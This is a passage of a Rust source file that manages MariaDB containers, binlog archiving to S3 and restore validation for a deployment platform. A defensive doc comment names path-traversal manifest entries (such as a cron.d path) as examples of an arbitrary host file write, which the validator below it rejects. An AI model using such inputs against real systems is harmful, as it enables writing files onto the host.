// SPDX-FileCopyrightText: 2024-2026 Temps Contributors
// SPDX-License-Identifier: MIT OR Apache-2.0

pub use temps_providers_core::externalsvc::naming::mariadb_container_name;

use crate::utils::ensure_network_exists;

use super::container_download::{gzip_file_out_of_container, CopyOutFailure};
use super::error::{EngineError, Result};
use super::port_util::{find_available_port, find_available_port_async};
use super::s3_multipart::{upload_produced, ProducedUploadError, UploadTarget};
use super::{
    ExternalService, HealthProbeResult, LogicalResource, NewServiceRestoreResult, RecoveryTarget,
    RuntimeEnvVar, ServiceConfig, ServiceResourceLimits, ServiceType,
};
use async_trait::async_trait;
use bollard::exec::CreateExecOptions;
use bollard::query_parameters::{InspectContainerOptions, StopContainerOptions};
use bollard::Docker;
use futures::StreamExt;
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap};
use std::sync::Arc;
use std::time::Duration;
use tokio::sync::RwLock;
use tokio::time::sleep;
use tracing::{debug, error, info, warn};

const MARIADB_INTERNAL_PORT: &str = "3306";

/// The port MariaDB listens on inside its container; the host port the
/// service is configured with is published to it.
const MARIADB_CONTAINER_PORT: &str = "3306/tcp";

/// Where a managed MariaDB container must be bound for the service to answer
/// at its stored port; nothing for an imported, operator-owned container.
fn mariadb_desired_ports(config: &MariaDbConfig) -> Vec<(&'static str, &str)> {
    match config.container_name {
        Some(_) => Vec::new(),
        None => vec![(MARIADB_CONTAINER_PORT, config.port.as_str())],
    }
}
const MARIADB_IMAGE_REFERENCE_EXAMPLE: &str =
    "ghcr.io/gotempsh/mariadb-walg@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

/// The managed MariaDB image: MariaDB 11.4 with WAL-G, pinned by digest to
/// the image `.github/workflows/mariadb-walg-image.yml` published, the same
/// one the console's "Managed + WAL-G" preset names.
pub const MARIADB_WALG_IMAGE: &str =
    "ghcr.io/gotempsh/mariadb-walg@sha256:fa4c9247f82c47ace7c1aa9b77010870f4905bbae57c4f0aa24ae6ba3b6cdbf3";

/// Default image for a MariaDB service that doesn't request a specific one:
/// the managed WAL-G image, so a service created without naming one passes
/// the immutable-digest rule (`validate_immutable_mariadb_image`) and can use
/// every backup engine, `mariadb_dump` as well as `mariadb_physical` and
/// continuous archiving. It is also the schema's advertised default, which a
/// client may fill in and send back as if the user had chosen it.
pub const MARIADB_DEFAULT_IMAGE: &str = MARIADB_WALG_IMAGE;

/// The default before [`MARIADB_DEFAULT_IMAGE`] was pinned: a mutable
/// upstream tag. Services created with it keep it, and it stays valid for
/// them (logical backups only) until their `docker_image` is updated; a new
/// request naming it is held to the immutable-digest rule like any other.
pub const LEGACY_MARIADB_DEFAULT_IMAGE: &str = "mariadb:lts";

/// Repositories a restore-time `docker_image` override may name, in addition
/// to whatever repository the source service already runs. See
/// [`crate::externalsvc::restore_image`] for why the override is constrained.
const RESTORE_IMAGE_REPOSITORIES: &[&str] = &["mariadb", "mysql"];

/// Environment variable an operator sets to allow additional MariaDB
/// repositories as a restore-time `docker_image` override (comma-separated).
/// Additive — it can only widen [`RESTORE_IMAGE_REPOSITORIES`], never shrink
/// it, so a typo cannot block a restore that worked before. Read once; restart
/// temps to change. Mirrors `TEMPS_ALLOWED_POSTGRES_DOCKER_IMAGES`.
pub(crate) const EXTRA_RESTORE_IMAGES_ENV: &str = "TEMPS_ALLOWED_MARIADB_DOCKER_IMAGES";

/// Operator additions to [`RESTORE_IMAGE_REPOSITORIES`], read once per process.
fn extra_restore_image_repositories() -> &'static [String] {
    static EXTRA: std::sync::OnceLock<Vec<String>> = std::sync::OnceLock::new();
    EXTRA.get_or_init(|| {
        crate::externalsvc::restore_image::extra_allowed_repositories(EXTRA_RESTORE_IMAGES_ENV)
    })
}
const MIN_PASSWORD_LENGTH: usize = 8;
const MARIADB_BACKUP_EXEC_TIMEOUT: Duration = Duration::from_secs(4 * 3600);
const MARIADB_IMAGE_PULL_TIMEOUT: Duration = Duration::from_secs(15 * 60);
const MARIADB_BINLOG_REPLAY_TIMEOUT: Duration = Duration::from_secs(5 * 60);
const MARIADB_RESTORE_HELPER_TIMEOUT: Duration = Duration::from_secs(15 * 60);
const MAX_BINLOG_POSITION: u64 = u32::MAX as u64;
const MAX_BINLOG_MANIFEST_BYTES: u64 = 1024 * 1024;
/// Compressed 64 KiB chunks of a binlog segment waiting for its upload.
const BINLOG_UPLOAD_CHANNEL_CAPACITY: usize = 8;
const MAX_BINLOG_SEGMENTS: usize = 4096;
const MAX_BINLOG_COMPRESSED_BYTES: u64 = 1024 * 1024 * 1024;
const MAX_BINLOG_UNCOMPRESSED_BYTES: u64 = 1024 * 1024 * 1024;
const MAX_RESTORE_COMPRESSED_BYTES: u64 = 1024 * 1024 * 1024 * 1024;
const MAX_RESTORE_UNCOMPRESSED_BYTES: u64 = 4 * 1024 * 1024 * 1024 * 1024;

fn walg_target_user_data(backup: &temps_entities::backups::Model) -> Result<Option<String>> {
    let metadata: serde_json::Value = serde_json::from_str(&backup.metadata).map_err(|error| {
        EngineError::engine_failure(
            "MariaDB",
            format!(
                "Backup {} has invalid metadata JSON: {}",
                backup.backup_id, error
            ),
        )
    })?;
    let Some(version) = metadata.get("walg_identity_version") else {
        return Ok(None);
    };
    if version.as_u64() != Some(1) {
        return Err(EngineError::engine_failure(
            "MariaDB",
            format!(
                "Backup {} uses unsupported WAL-G identity version {}",
                backup.backup_id, version
            ),
        ));
    }
    let value = metadata.get("walg_target_user_data").ok_or_else(|| {
        EngineError::engine_failure(
            "MariaDB",
            format!(
                "Backup {} is missing its WAL-G target user data",
                backup.backup_id
            ),
        )
    })?;
    if value
        .get("temps_backup_id")
        .and_then(serde_json::Value::as_str)
        != Some(backup.backup_id.as_str())
    {
        return Err(EngineError::engine_failure(
            "MariaDB",
            format!(
                "Backup {} has WAL-G target user data for a different backup",
                backup.backup_id
            ),
        ));
    }
    serde_json::to_string(value).map(Some).map_err(|error| {
        EngineError::engine_failure(
            "MariaDB",
            format!(
                "Failed to serialize WAL-G target user data for backup {}: {}",
                backup.backup_id, error
            ),
        )
    })
}

/// Resource/tuning profile for Temps-managed MariaDB containers.
///
/// A MariaDB service is a shared database server: linked projects receive
/// separate databases inside this container, not separate MariaDB daemons.
#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize, JsonSchema, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum MariaDbSizeProfile {
    /// Conservative default for single-node 4 GiB and 8 GiB hosts.
    #[default]
    Small,
    /// Larger shared service profile for hosts with more spare memory.
    Standard,
    /// Minimal cgroup limits; use when the host is dedicated to this service.
    Dedicated,
}

impl MariaDbSizeProfile {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Small => "small",
            Self::Standard => "standard",
            Self::Dedicated => "dedicated",
        }
    }

    pub fn parse(value: &str) -> Option<Self> {
        match value.trim().to_ascii_lowercase().as_str() {
            "small" => Some(Self::Small),
            "standard" => Some(Self::Standard),
            "dedicated" => Some(Self::Dedicated),
            _ => None,
        }
    }

    pub fn default_resource_limits(self) -> ServiceResourceLimits {
        match self {
            Self::Small => ServiceResourceLimits {
                memory_mb: Some(512),
                memory_swap_mb: Some(768),
                nano_cpus: Some(750_000_000),
                cpu_shares: None,
                shm_size_mb: None,
            },
            Self::Standard => ServiceResourceLimits {
                memory_mb: Some(1024),
                memory_swap_mb: Some(1536),
                nano_cpus: Some(1_500_000_000),
                cpu_shares: None,
                shm_size_mb: None,
            },
            Self::Dedicated => ServiceResourceLimits {
                memory_mb: None,
                memory_swap_mb: None,
                nano_cpus: None,
                cpu_shares: Some(2048),
                shm_size_mb: None,
            },
        }
    }

    pub fn server_args(self) -> Vec<String> {
        let (
            buffer_pool,
            max_connections,
            table_open_cache,
            thread_cache_size,
            tmp_table_size,
            performance_schema,
        ) = match self {
            Self::Small => ("128M", "50", "256", "16", "32M", "OFF"),
            Self::Standard => ("384M", "100", "400", "32", "64M", "ON"),
            Self::Dedicated => ("1024M", "200", "800", "64", "128M", "ON"),
        };

        vec![
            "--skip-name-resolve".to_string(),
            format!("--innodb-buffer-pool-size={buffer_pool}"),
            format!("--max-connections={max_connections}"),
            format!("--table-open-cache={table_open_cache}"),
            format!("--thread-cache-size={thread_cache_size}"),
            format!("--tmp-table-size={tmp_table_size}"),
            format!("--max-heap-table-size={tmp_table_size}"),
            format!("--performance-schema={performance_schema}"),
        ]
    }
}

/// How often closed binary-log segments are shipped to S3 — the PITR
/// granularity (recovery-point objective) for a MariaDB service.
///
/// MariaDB has no continuous archiver, so a background task ships rotated
/// binlogs on this cadence (see the binlog archiver). Smaller intervals lower
/// the worst-case data loss on restore at the cost of more frequent S3
/// uploads; the residual RPO is one interval. `binlog_expire_logs_seconds` is
/// derived from this value to always exceed the ship interval, so a segment is
/// never purged locally before it has been archived.
#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize, JsonSchema, PartialEq, Eq)]
pub enum BinlogArchiveInterval {
    /// Ship every minute — lowest RPO, highest S3 churn.
    #[serde(rename = "1m")]
    Min1,
    /// Ship every 5 minutes (default).
    #[default]
    #[serde(rename = "5m")]
    Min5,
    /// Ship every 15 minutes.
    #[serde(rename = "15m")]
    Min15,
    /// Ship every 60 minutes — lowest churn, highest RPO.
    #[serde(rename = "60m")]
    Min60,
}

impl BinlogArchiveInterval {
    /// Ship cadence in seconds.
    pub fn seconds(self) -> u64 {
        match self {
            Self::Min1 => 60,
            Self::Min5 => 300,
            Self::Min15 => 900,
            Self::Min60 => 3600,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Min1 => "1m",
            Self::Min5 => "5m",
            Self::Min15 => "15m",
            Self::Min60 => "60m",
        }
    }

    /// Local binlog retention (`binlog_expire_logs_seconds`). Kept well beyond
    /// the ship interval (>= 6x, floor 1h) so a segment is never purged before
    /// the archiver has shipped it — the continuity invariant for PITR.
    pub fn binlog_expire_seconds(self) -> u64 {
        (self.seconds() * 6).max(3600)
    }
}

/// Derive a stable, non-zero `server-id` for a MariaDB service from its name.
///
/// `--log-bin` requires a non-zero `server-id`. These standalone servers do
/// not replicate with each other, so uniqueness is not strictly required, but
/// deriving a stable value from the name keeps it consistent across recreates
/// and avoids collisions if two are ever wired into replication. FNV-1a hash
/// mapped into `1..=2_000_000_000`.
fn stable_server_id(name: &str) -> u32 {
    let mut h: u64 = 0xcbf2_9ce4_8422_2325; // FNV-1a offset basis
    for b in name.bytes() {
        h ^= b as u64;
        h = h.wrapping_mul(0x0000_0100_0000_01b3); // FNV-1a prime
    }
    (h % 2_000_000_000) as u32 + 1
}

/// Binary-logging server args appended to a MariaDB container's command so the
/// service is PITR-capable: ROW-format binlog, a stable server-id, durable
/// flushing (`sync_binlog=1` so a committed-but-unsynced binlog tail is not
/// lost on crash), and a derived retention window.
///
/// Credentials are never involved here — these are purely server tuning flags.
fn binlog_server_args(server_id: u32, interval: BinlogArchiveInterval) -> Vec<String> {
    vec![
        "--log-bin=mysql-bin".to_string(),
        "--binlog-format=ROW".to_string(),
        format!("--server-id={server_id}"),
        "--sync-binlog=1".to_string(),
        format!(
            "--binlog-expire-logs-seconds={}",
            interval.binlog_expire_seconds()
        ),
    ]
}

/// The command a MariaDB service's server runs with: its size profile's
/// tuning plus binary logging, the same on this host and on a worker, so a
/// worker's MariaDB archives the binary logs a point-in-time recovery needs.
pub fn mariadb_server_command(
    service_name: &str,
    size_profile: MariaDbSizeProfile,
    interval: BinlogArchiveInterval,
) -> Vec<String> {
    let mut args = size_profile.server_args();
    args.extend(binlog_server_args(stable_server_id(service_name), interval));
    args
}

/// Why a MariaDB in `container_name` has no binary logs to archive: it was
/// created without `--log-bin`, which only a container's creation sets.
/// Services created since binary logging became part of the server command
/// have it; an older container gets it when it is created again.
pub fn binary_logging_off_reason(container_name: &str) -> String {
    format!(
        "binary logging is off in container '{container_name}' (the server was started without \
         --log-bin), so there are no binary logs to archive and point-in-time recovery is \
         unavailable; base backups still work. The flag is set when the container is created: \
         a container created again from the service's configuration (an image upgrade does \
         this) starts with binary logging on"
    )
}

/// `SELECT @@global.log_bin`: `1`/`ON` or `0`/`OFF` on the last line of the
/// client's output (anything before it is a client warning). `None` for
/// any other answer.
fn parse_log_bin(output: &str) -> Option<bool> {
    let answer = output
        .lines()
        .map(str::trim)
        .rfind(|line| !line.is_empty())?;
    match answer.to_ascii_uppercase().as_str() {
        "1" | "ON" => Some(true),
        "0" | "OFF" => Some(false),
        _ => None,
    }
}

/// Dump every user database as SQL. Each schema name is one argument after
/// `--`, so a name can never be read as an option. A listing that fails ends
/// the script: it is not a server without databases.
const DUMP_DATABASES_SHELL: &str = "if command -v mariadb >/dev/null 2>&1; then client=mariadb; else client=mysql; fi; \
     if command -v mariadb-dump >/dev/null 2>&1; then dump=mariadb-dump; else dump=mysqldump; fi; \
     dbs=$($client -N -B -uroot -e \"SELECT SCHEMA_NAME FROM information_schema.SCHEMATA WHERE SCHEMA_NAME NOT IN ('information_schema','mysql','performance_schema','sys') ORDER BY SCHEMA_NAME\") \
     || { status=$?; echo \"temps: listing the databases failed with status $status\" >&2; exit \"$status\"; }; \
     if [ -z \"$dbs\" ]; then \
         echo '-- No user databases to dump'; \
         exit 0; \
     fi; \
     set -f; IFS='\n'; set -- $dbs; unset IFS; \
     $dump --single-transaction --quick -uroot --databases -- \"$@\"";

/// The answer of `wc -c` on a closed, non-empty segment.
fn parse_binlog_size(output: &str) -> std::result::Result<u64, String> {
    match output.trim().parse::<u64>() {
        Ok(0) => Err("the file is empty".to_string()),
        Ok(size) => Ok(size),
        Err(_) => Err(format!("wc -c answered {:?}", output.trim())),
    }
}

/// Manifest describing which binary-log segments have been shipped to S3 for
/// a MariaDB service. Stored at the `binlog/manifest.json` key. The restore
/// path reads this to know the contiguous set of segments available to replay.
///
/// Filenames are stored bare (e.g. `mysql-bin.000007`), without the `.gz`
/// suffix the on-disk S3 objects carry.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct BinlogManifest {
    /// The highest segment shipped so far (lexicographically). `None` before
    /// the first segment is archived. Gates the to-ship set on each run.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub last_shipped_file: Option<String>,
    /// RFC 3339 timestamp of the last successful manifest update.
    #[serde(default)]
    pub updated_at: String,
    /// Every segment shipped to S3, in ship order.
    #[serde(default)]
    pub shipped_files: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct MariaDbBinlogCoordinate {
    file: String,
    position: u64,
    gtid: String,
}

struct BoundedChunkReader {
    receiver: tokio::sync::mpsc::Receiver<std::result::Result<bytes::Bytes, String>>,
    current: std::io::Cursor<bytes::Bytes>,
}

impl std::io::Read for BoundedChunkReader {
    fn read(&mut self, buffer: &mut [u8]) -> std::io::Result<usize> {
        loop {
            let read = std::io::Read::read(&mut self.current, buffer)?;
            if read > 0 {
                return Ok(read);
            }
            match self.receiver.blocking_recv() {
                Some(Ok(chunk)) => self.current = std::io::Cursor::new(chunk),
                Some(Err(reason)) => {
                    return Err(std::io::Error::other(reason));
                }
                None => return Ok(0),
            }
        }
    }
}

/// Longest binlog filename we will accept. Real names are ~20 characters
/// (`mysql-bin.000007`); this only exists to bound the S3 key we build.
const MAX_BINLOG_FILE_NAME_LEN: usize = 255;

/// Whether `file` is a safe bare binlog filename.
///
/// The manifest is read back from S3, and PITR restore can be pointed at a
/// caller-supplied backup location / S3 source. Restore writes each entry to
/// `dest_dir.join(file)` on the control-plane host, and `PathBuf::join` does
/// not confine an absolute path or `..` to the base directory — so a manifest
/// entry like `/tmp/payload` or `../../etc/cron.d/x` would be an arbitrary
/// host file write. The same string is also interpolated into an S3 object
/// key, where `..` would read outside the service's own binlog prefix.
///
/// Accept only what MariaDB actually produces: a single path component of
/// `[A-Za-z0-9._-]`, never `.` or `..`.
pub(crate) fn is_safe_binlog_file_name(file: &str) -> bool {
    if file.is_empty() || file.len() > MAX_BINLOG_FILE_NAME_LEN {
        return false;
    }
    if file == "." || file == ".." {
        return false;
    }
    file.chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

/// Input configuration for creating a MariaDB service.
#[derive(Debug, Clone, Deserialize, JsonSchema)]
#[schemars(
    title = "MariaDB Configuration",
    description = "Configuration for MariaDB service"
)]
pub struct MariaDbInputConfig {
    /// MariaDB host address.
    #[serde(default = "default_host")]
    #[schemars(example = example_host(), default = "default_host")]
    pub host: String,

    /// MariaDB host port (auto-assigned if not provided).
    #[schemars(example = example_port())]
    pub port: Option<String>,

    /// Initial application database.
    #[serde(default = "default_database")]
    #[schemars(example = example_database(), default = "default_database")]
    pub database: String,

    /// Initial application user.
    #[serde(default = "default_username")]
    #[schemars(example = example_username(), default = "default_username")]
    pub username: String,

    /// Application user password (auto-generated if not provided or too short).
    #[serde(default, deserialize_with = "deserialize_optional_password")]
    #[schemars(
        with = "Option<String>",
        example = example_password(),
        description = "Application user password (minimum 8 characters, auto-generated if not provided)"
    )]
    pub password: Option<String>,

    /// Root password used by Temps for administrative provisioning.
    #[serde(default, deserialize_with = "deserialize_optional_password")]
    #[schemars(
        with = "Option<String>",
        example = example_root_password(),
        description = "Root password (minimum 8 characters, auto-generated if not provided)"
    )]
    pub root_password: Option<String>,

    /// Full Docker image reference.
    #[serde(default = "default_docker_image")]
    #[schemars(example = example_docker_image(), default = "default_docker_image")]
    pub docker_image: String,

    /// Managed service size/tuning profile.
    #[serde(default)]
    pub size_profile: MariaDbSizeProfile,

    /// Point-in-time-recovery granularity: how often binary logs are shipped
    /// to S3. Smaller = less data lost on restore, more frequent uploads.
    #[serde(default)]
    pub binlog_archive_interval: BinlogArchiveInterval,

    /// Real Docker container name when this service was imported from an
    /// existing MariaDB-compatible container (set by `import_from_container`,
    /// never user-editable — omitted from the create form). Overrides the
    /// derived `mariadb-{name}` container name so internal addressing
    /// targets the actual pre-existing container instead of a synthesized
    /// name that doesn't exist.
    ///
    /// Deserialized through `deserialize_optional_non_empty` as a second,
    /// independent guard alongside `#[schemars(skip)]`: an empty string here
    /// previously made `init` treat the service as imported (skipping
    /// container creation) and fail with a Docker 301 on
    /// `POST /containers//start` — normalize blank to `None` regardless of
    /// how the value reaches this struct.
    #[serde(default, deserialize_with = "deserialize_optional_non_empty")]
    #[schemars(skip)]
    pub container_name: Option<String>,

    /// Extra container environment variables, e.g.
    /// `{"MALLOC_ARENA_MAX": "2"}`. Variables Temps manages are refused:
    /// `MARIADB_*` and `MYSQL_*` (credentials, initialization, client
    /// settings), `TZ` (pinned to UTC for point-in-time recovery), loader and
    /// proxy settings, backup storage (`AWS_*`, `WALG_*`) and `TEMPS_*`.
    /// Values of secret-like names (passwords, tokens, keys) are write-only.
    /// Applied by recreating the container, data kept, when the service is
    /// updated.
    #[serde(default)]
    #[schemars(
        with = "Option<BTreeMap<String, String>>",
        example = mariadb_env_example()
    )]
    pub env: Option<serde_json::Value>,
}

fn mariadb_env_example() -> BTreeMap<&'static str, &'static str> {
    BTreeMap::from([("MALLOC_ARENA_MAX", "2")])
}

/// Internal runtime configuration for MariaDB service.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MariaDbConfig {
    pub host: String,
    pub port: String,
    pub database: String,
    pub username: String,
    pub password: String,
    pub root_password: String,
    pub docker_image: String,
    /// Real container name for imported services — see
    /// `MariaDbInputConfig::container_name`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub container_name: Option<String>,
    #[serde(default)]
    pub size_profile: MariaDbSizeProfile,
    #[serde(default)]
    pub binlog_archive_interval: BinlogArchiveInterval,
    /// Operator environment overrides (the `env` parameter), validated
    /// against [`crate::env_overrides::MARIADB_ENV_POLICY`] when stored.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub env_overrides: BTreeMap<String, String>,
}

/// Environment of a MariaDB container: what Temps sets, then the operator's
/// overrides (which never name a variable Temps sets: the policy refuses
/// `MARIADB_*`, `MYSQL_*` and `TZ`).
fn mariadb_container_env(config: &MariaDbConfig) -> Vec<String> {
    let mut env = vec![
        format!("MARIADB_ROOT_PASSWORD={}", config.root_password),
        format!("MARIADB_DATABASE={}", config.database),
        format!("MARIADB_USER={}", config.username),
        format!("MARIADB_PASSWORD={}", config.password),
        "MARIADB_AUTO_UPGRADE=1".to_string(),
        // Pin the server timezone to UTC so binlog event timestamps — and
        // therefore PITR `mysqlbinlog --stop-datetime` targets — are
        // unambiguous. RecoveryTarget::Time is UTC; without this the
        // recovery target could be misinterpreted in the host's local TZ.
        "TZ=UTC".to_string(),
    ];
    crate::env_overrides::apply_to_container_env(&mut env, &config.env_overrides);
    env
}

impl From<MariaDbInputConfig> for MariaDbConfig {
    fn from(input: MariaDbInputConfig) -> Self {
        Self {
            host: input.host,
            port: input.port.unwrap_or_else(|| {
                find_available_port(3306)
                    .map(|p| p.to_string())
                    .unwrap_or_else(|| "3306".to_string())
            }),
            database: input.database,
            username: input.username,
            password: input.password.unwrap_or_else(generate_password),
            root_password: input.root_password.unwrap_or_else(generate_password),
            docker_image: input.docker_image,
            container_name: input.container_name,
            size_profile: input.size_profile,
            binlog_archive_interval: input.binlog_archive_interval,
            env_overrides: crate::env_overrides::stored_overrides(input.env.as_ref()),
        }
    }
}

fn deserialize_optional_password<'de, D>(deserializer: D) -> Result<Option<String>, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let opt: Option<String> = Option::deserialize(deserializer)?;
    Ok(match opt {
        Some(s) if !s.is_empty() && s.len() >= MIN_PASSWORD_LENGTH => Some(s),
        _ => None,
    })
}

/// Treats a blank string the same as an absent value. Used for
/// `container_name` so a stray `""` (e.g. from a generic parameters-edit
/// path that isn't schema-driven) can never be mistaken for "this service is
/// imported from an existing container" — see `MariaDbInputConfig::container_name`.
fn deserialize_optional_non_empty<'de, D>(deserializer: D) -> Result<Option<String>, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let opt: Option<String> = Option::deserialize(deserializer)?;
    Ok(opt.filter(|s| !s.is_empty()))
}

fn default_host() -> String {
    "localhost".to_string()
}

fn default_database() -> String {
    "app".to_string()
}

fn default_username() -> String {
    "app".to_string()
}

/// Mirrors the runtime fallback in `parameter_strategies.rs` (which already
/// substitutes `MARIADB_DEFAULT_IMAGE` for a missing/empty `docker_image` at
/// request time) so the *advertised* schema agrees with actual behavior:
/// without this, `schemars` marks `docker_image` required with no default,
/// and a client that renders this field as hidden/preset-owned (filling it in
/// only after its own form validation runs) rejects the submission before
/// ever sending a request the server would have accepted.
fn default_docker_image() -> String {
    MARIADB_DEFAULT_IMAGE.to_string()
}

fn mariadb_image_pull_failure_message(image: &str, error: &str) -> String {
    format!("Failed to pull MariaDB image {image}: {error}")
}

pub fn validate_immutable_mariadb_image(image: &str) -> std::result::Result<(), String> {
    let digest = image
        .strip_prefix("sha256:")
        .or_else(|| image.rsplit_once("@sha256:").map(|(_, digest)| digest));
    let Some(digest) = digest else {
        return Err(format!(
            "MariaDB WAL-G image must be immutable; configure repository@sha256:<64-hex-digest> (for example {MARIADB_IMAGE_REFERENCE_EXAMPLE}) or a local sha256:<64-hex-image-id>"
        ));
    };
    if digest.len() != 64 || !digest.bytes().all(|byte| byte.is_ascii_hexdigit()) {
        return Err(
            "MariaDB WAL-G image digest must contain exactly 64 hexadecimal characters".into(),
        );
    }
    if image.contains('@')
        && image
            .split_once('@')
            .is_some_and(|(repository, _)| repository.is_empty())
    {
        return Err("MariaDB WAL-G image digest is missing its repository name".into());
    }
    Ok(())
}

/// Enforces the immutable-digest requirement for a stored `docker_image`,
/// except [`LEGACY_MARIADB_DEFAULT_IMAGE`], which services created before
/// the default was pinned still run.
pub fn validate_mariadb_image(image: &str) -> std::result::Result<(), String> {
    if image == LEGACY_MARIADB_DEFAULT_IMAGE {
        return Ok(());
    }
    validate_immutable_mariadb_image(image)
}

fn example_host() -> &'static str {
    "localhost"
}

fn example_port() -> &'static str {
    "3306"
}

fn example_database() -> &'static str {
    "app"
}

fn example_username() -> &'static str {
    "app"
}

fn example_password() -> &'static str {
    "your-secure-password"
}

fn example_root_password() -> &'static str {
    "your-secure-root-password"
}

fn example_docker_image() -> &'static str {
    MARIADB_IMAGE_REFERENCE_EXAMPLE
}

fn generate_password() -> String {
    use rand::{distr::Alphanumeric, RngExt};
    rand::rng()
        .sample_iter(&Alphanumeric)
        .take(24)
        .map(char::from)
        .collect()
}

pub struct MariaDbService {
    name: String,
    config: Arc<RwLock<Option<MariaDbConfig>>>,
    resource_limits: Arc<RwLock<ServiceResourceLimits>>,
    docker: Arc<Docker>,
}

impl MariaDbService {
    /// Load the stored configuration, side-effect free, so `start()` can
    /// reconcile changed environment overrides. Only when nothing is loaded
    /// yet and `init` has stored the port and passwords, which the parser would
    /// otherwise generate; otherwise `start()` starts the container as is.
    async fn load_stored_config(&self, service_config: &ServiceConfig) -> Result<()> {
        let loaded = self.config.read().await.is_some();
        if !loaded
            && super::has_stored_values(
                &service_config.parameters,
                &["port", "password", "root_password"],
            )
        {
            let limits = ServiceResourceLimits::from_parameters(&service_config.parameters);
            let config = self.get_mariadb_config(service_config.clone())?;
            *self.config.write().await = Some(config);
            *self.resource_limits.write().await = limits;
        }
        Ok(())
    }

    pub fn new(name: String, docker: Arc<Docker>) -> Self {
        Self {
            name,
            config: Arc::new(RwLock::new(None)),
            resource_limits: Arc::new(RwLock::new(ServiceResourceLimits::default())),
            docker,
        }
    }

    fn get_container_name(&self) -> String {
        mariadb_container_name(&self.name)
    }

    /// The container this service actually runs in: the imported container's
    /// real name when `config.container_name` is set, otherwise the derived
    /// `mariadb-{name}`. Every operation that talks to the live container
    /// (admin SQL, backup, restore, binlog shipping, start/stop) must resolve
    /// through this, not `get_container_name()` directly, or it targets a
    /// synthesized name that doesn't exist for imported services.
    fn get_live_container_name(&self, config: &MariaDbConfig) -> String {
        config
            .container_name
            .clone()
            .unwrap_or_else(|| self.get_container_name())
    }

    fn normalize_binlog_filename(raw: &str) -> Result<String> {
        let filename = raw.trim().trim_matches(['\'', '"']);
        let filename = filename.strip_prefix("./").unwrap_or(filename);
        Self::validate_binlog_filename(filename)?;
        Ok(filename.to_string())
    }

    fn validate_binlog_filename(filename: &str) -> Result<()> {
        let valid = filename.len() <= 255
            && filename.rsplit_once('.').is_some_and(|(prefix, sequence)| {
                !prefix.is_empty()
                    && prefix
                        .bytes()
                        .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'-'))
                    && !sequence.is_empty()
                    && sequence.len() <= 20
                    && sequence.bytes().all(|byte| byte.is_ascii_digit())
                    && sequence.parse::<u64>().is_ok_and(|value| value > 0)
            });

        if !valid {
            return Err(EngineError::engine_failure("MariaDB", format!("Invalid MariaDB binlog filename '{}': expected a safe basename like mysql-bin.000001",
                filename)));
        }
        Ok(())
    }

    fn parse_binlog_position(raw: &str, context: &str) -> Result<u64> {
        let position = raw.parse::<u64>().map_err(|error| {
            EngineError::engine_failure(
                "MariaDB",
                format!(
                    "Invalid MariaDB binlog position '{}' in {}: {}",
                    raw, context, error
                ),
            )
        })?;
        if !(4..=MAX_BINLOG_POSITION).contains(&position) {
            return Err(EngineError::engine_failure(
                "MariaDB",
                format!(
                    "Invalid MariaDB binlog position {} in {}: expected 4..={}",
                    position, context, MAX_BINLOG_POSITION
                ),
            ));
        }
        Ok(position)
    }

    fn validate_binlog_manifest(manifest: &BinlogManifest) -> Result<()> {
        if manifest.shipped_files.len() > MAX_BINLOG_SEGMENTS {
            return Err(EngineError::engine_failure(
                "MariaDB",
                format!(
                    "MariaDB binlog manifest contains {} segments; limit is {}",
                    manifest.shipped_files.len(),
                    MAX_BINLOG_SEGMENTS
                ),
            ));
        }
        if let Some(file) = &manifest.last_shipped_file {
            Self::validate_binlog_filename(file)?;
        }
        for file in &manifest.shipped_files {
            Self::validate_binlog_filename(file)?;
        }
        Ok(())
    }

    async fn stream_gzip_body_to_file_bounded(
        mut body: aws_sdk_s3::primitives::ByteStream,
        output_path: &std::path::Path,
        label: &str,
        max_compressed_bytes: u64,
        max_uncompressed_bytes: u64,
    ) -> Result<u64> {
        use std::io::Read;

        let (sender, receiver) = tokio::sync::mpsc::channel(2);
        let output = output_path.to_path_buf();
        let decode_label = label.to_string();
        let decoder = tokio::task::spawn_blocking(move || {
            let reader = BoundedChunkReader {
                receiver,
                current: std::io::Cursor::new(bytes::Bytes::new()),
            };
            let mut decoder = flate2::read::GzDecoder::new(reader).take(max_uncompressed_bytes + 1);
            let mut file = std::fs::File::create(&output).map_err(|error| {
                EngineError::engine_failure(
                    "MariaDB",
                    format!(
                        "Failed to create decompressed MariaDB {} at {}: {}",
                        decode_label,
                        output.display(),
                        error
                    ),
                )
            })?;
            let written = std::io::copy(&mut decoder, &mut file).map_err(|error| {
                EngineError::engine_failure(
                    "MariaDB",
                    format!("Failed to gunzip MariaDB {}: {}", decode_label, error),
                )
            })?;
            if written == 0 || written > max_uncompressed_bytes {
                drop(file);
                let _ = std::fs::remove_file(&output);
                return Err(EngineError::engine_failure(
                    "MariaDB",
                    format!(
                        "MariaDB {} decompressed to {} bytes; expected 1..={} bytes",
                        decode_label, written, max_uncompressed_bytes
                    ),
                ));
            }
            Ok(written)
        });

        let mut compressed_bytes = 0_u64;
        let producer_result = async {
            while let Some(chunk) = body.next().await {
                let chunk = chunk.map_err(|error| {
                    EngineError::engine_failure(
                        "MariaDB",
                        format!("Failed to stream compressed MariaDB {}: {}", label, error),
                    )
                })?;
                compressed_bytes = compressed_bytes
                    .checked_add(chunk.len() as u64)
                    .ok_or_else(|| {
                        EngineError::engine_failure(
                            "MariaDB",
                            format!("MariaDB {} compressed size overflow", label),
                        )
                    })?;
                if compressed_bytes > max_compressed_bytes {
                    return Err(EngineError::engine_failure(
                        "MariaDB",
